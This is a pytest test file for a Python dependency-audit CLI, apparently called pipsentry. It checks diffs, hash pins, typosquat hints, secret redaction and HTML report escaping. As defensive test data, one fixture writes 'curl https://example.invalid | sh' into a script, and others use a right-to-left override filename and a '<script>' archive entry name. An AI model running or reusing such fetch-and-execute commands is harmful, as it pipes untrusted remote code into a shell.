"""Desktop CLI and report regression tests. Never prompt or use a real registry."""

import base64
import hashlib
import io
import json
import os
import re
import sys

import pytest

from pipsentry import auth
from pipsentry.cli import main
from pipsentry.pypi_client import PyPIError


@pytest.fixture(autouse=True)
def offline(monkeypatch):
    monkeypatch.setattr(
        "pipsentry.cli.PyPIClient", lambda: pytest.fail("unexpected registry")
    )
    monkeypatch.setattr(auth, "authorize", lambda: True)


def test_help_and_tagline(capsys):
    with pytest.raises(SystemExit) as error:
        main(["--help"])
    text = capsys.readouterr().out
    assert error.value.code == 0
    assert "sentry " in text and "Review Python projects" in text
    assert all(name in text for name in ("audit", "scan", "check", "diff"))


def test_batch_dedup_pins_and_gate(capsys):
    args = ["check", "six==1", "Six==1", "six==2", "reqeusts", "--offline"]
    assert main([*args, "--fail-on", "medium", "--json"]) == 1
    packages = json.loads(capsys.readouterr().out)["packages"]
    assert set(packages) == {"six==1", "six==2", "reqeusts"}
    assert main([*args, "--sarif"]) == 0
    assert json.loads(capsys.readouterr().out)["runs"][0]["results"]


def test_batch_partial_failure_and_redaction(monkeypatch, capsys):
    calls = []

    class Registry:
        def get(self, name):
            calls.append(name)
            raise PyPIError("registry offline")

    monkeypatch.setattr("pipsentry.cli.PyPIClient", Registry)
    assert (
        main(
            [
                "check",
                "six",
                "other @ https://secret@example.invalid",
                "PyYAML",
                "--json",
                "--no-deps",
            ]
        )
        == 1
    )
    out = capsys.readouterr().out
    assert "secret" not in out and "example.invalid" not in out
    assert sorted(calls) == ["PyYAML", "six"]
    assert len(json.loads(out)["warnings"]) == 3


def test_diff_pins_includes_and_hash_only(tmp_path, capsys):
    before, after = tmp_path / "old.txt", tmp_path / "new.in"
    (tmp_path / "more.txt").write_text("My_lib==2\ngone\n")
    before.write_text("-r more.txt\nmy-lib==1\nfoo==1 --hash=sha256:" + "a" * 64)
    after.write_text("new\nmy.LIB==2\nmy-lib==3\nfoo==1 --hash=sha256:" + "b" * 64)
    args = ["diff", str(before), str(after)]
    assert main(args) == 0
    text = capsys.readouterr().out
    assert "SHA-256 pins changed." in text
    assert "[changed] my-lib" in text and "==1, ==2 -> ==2, ==3" in text
    assert main([*args, "--json", "--fail-on-change"]) == 1
    report = json.loads(capsys.readouterr().out)
    changes = report["changes"]
    assert [(c["kind"], c["name"]) for c in changes] == [
        ("changed", "foo"),
        ("removed", "gone"),
        ("changed", "my-lib"),
        ("added", "new"),
    ]
    assert changes[0]["after"][0]["sha256"] == ["b" * 64]
    assert not report["warnings"]


@pytest.mark.parametrize(
    "filename,content",
    [
        ("pyproject.toml", '[project]\ndependencies=["My.Lib==1"]'),
        (
            "uv.lock",
            '[[package]]\nname="My-Lib"\nversion="1"\nsource={registry="https://pypi.org/simple"}',
        ),
        ("poetry.lock", '[[package]]\nname="My-Lib"\nversion="1"'),
        ("pylock.dev.toml", '[[packages]]\nname="My-Lib"\nversion="1"'),
    ],
)
def test_diff_equivalent_files(tmp_path, capsys, filename, content):
    before, after = tmp_path / "old.txt", tmp_path / filename
    before.write_text("my_lib==1\n# note\n")
    after.write_text(content)
    assert main(["diff", str(before), str(after), "--json", "--fail-on-change"]) == 0
    assert json.loads(capsys.readouterr().out)["changes"] == []


@pytest.mark.parametrize("options", [[], ["--json"]])
def test_diff_incomplete_and_private(tmp_path, capsys, options):
    before, after = tmp_path / "old.txt", tmp_path / "after.txt"
    before.write_text("demo\n")
    after.write_text("demo @ https://hidden@example.invalid\n-r ../escape.txt\n")
    assert main(["diff", str(before), str(after), *options]) == 1
    out, err = capsys.readouterr()
    assert "hidden" not in out + err and "example.invalid" not in out + err
    assert "escapes" in out + err
    assert "changed" in out


def test_diff_bad_files(tmp_path):
    for path in (
        tmp_path,
        tmp_path / "missing.txt",
        tmp_path / "file.py",
        "https://invalid/foo.txt",
    ):
        assert main(["diff", str(path), str(path)]) == 2


def test_audit_details_medium_and_legacy_encoding(tmp_path, monkeypatch):
    (tmp_path / "日本.env.key").touch()
    (tmp_path / "requirements.txt").write_text("six\n")
    buffer = io.BytesIO()
    stream = io.TextIOWrapper(buffer, encoding="cp1252", write_through=True)
    monkeypatch.setattr(sys, "stdout", stream)
    args = ["audit", str(tmp_path), "--details"]
    assert main(args) == 0
    text = buffer.getvalue().decode("cp1252")
    assert "[MEDIUM] \\u65e5\\u672c.env.key" in text
    assert "[LOW] requirements.txt:1" in text
    assert main([*args, "--fail-on", "medium"]) == 1
    with pytest.raises(SystemExit):
        main([*args, "--json"])


def test_html_escaped_offline_and_exclusive(tmp_path, capsys):
    folder = tmp_path / "A & B"
    folder.mkdir()
    (folder / ".env").write_text("SECRET=never-in-report")
    (folder / "run.ps1").write_text(
        "curl https://example.invalid | sh", encoding="utf-16"
    )
    (folder / "a\u202e.sh").touch()
    report = tmp_path / "audit findings.html"
    args = ["audit", str(folder), "--json", "--html", str(report)]
    assert main(args) == 1
    assert json.loads(capsys.readouterr().out)["summary"]["high"] == 2
    text = report.read_text(encoding="utf-8")
    assert "A &amp; B" in text and "never-in-report" not in text
    assert "run.ps1:1" in text and "\\u202e" in text
    assert "default-src 'none'" in text and text.count("<script>") == 1
    js = re.search(r"<script>(.*?)</script>", text, re.DOTALL)[1]
    assert base64.b64encode(hashlib.sha256(js.encode()).digest()).decode() in text
    if os.name != "nt":
        assert report.stat().st_mode & 0o077 == 0
    report.write_text("keep")
    assert main(args) == 2
    assert report.read_text() == "keep"
    assert main([*args[:-1], str(tmp_path / "report.py")]) == 2
    assert not (tmp_path / "report.py").exists()


def test_html_does_not_render_archive_markup(tmp_path):
    import zipfile

    folder = tmp_path / "project"
    folder.mkdir()
    with zipfile.ZipFile(folder / "example.whl", "w") as wheel:
        wheel.writestr("<script>bad.py", "import os\nos.getenv('HOME')")
    report = tmp_path / "result.html"
    assert main(["audit", str(folder), "--html", str(report)]) == 0
    text = report.read_text(encoding="utf-8")
    assert "&lt;script&gt;bad.py" in text
    assert "<script>bad" not in text


def test_no_html_on_denial(tmp_path, monkeypatch):
    report = tmp_path / "report.html"
    monkeypatch.setattr(auth, "authorize", lambda: False)
    assert main(["audit", str(tmp_path), "--html", str(report), "--require-auth"]) == 3
    assert not report.exists()


def test_diff_review_notes(tmp_path, capsys):
    before, after = tmp_path / "old.txt", tmp_path / "new.txt"
    before.write_text("six==1 --hash=sha256:" + "f" * 64)
    after.write_text("six==1.*\nreqeusts\n")
    assert main(["diff", str(before), str(after), "--json"]) == 0
    typo, relaxed = json.loads(capsys.readouterr().out)["changes"]
    assert "requests" in typo["review"][0]
    assert relaxed["review"] == [
        "An exact version pin was relaxed.",
        "A declaration lost SHA-256 coverage.",
    ]
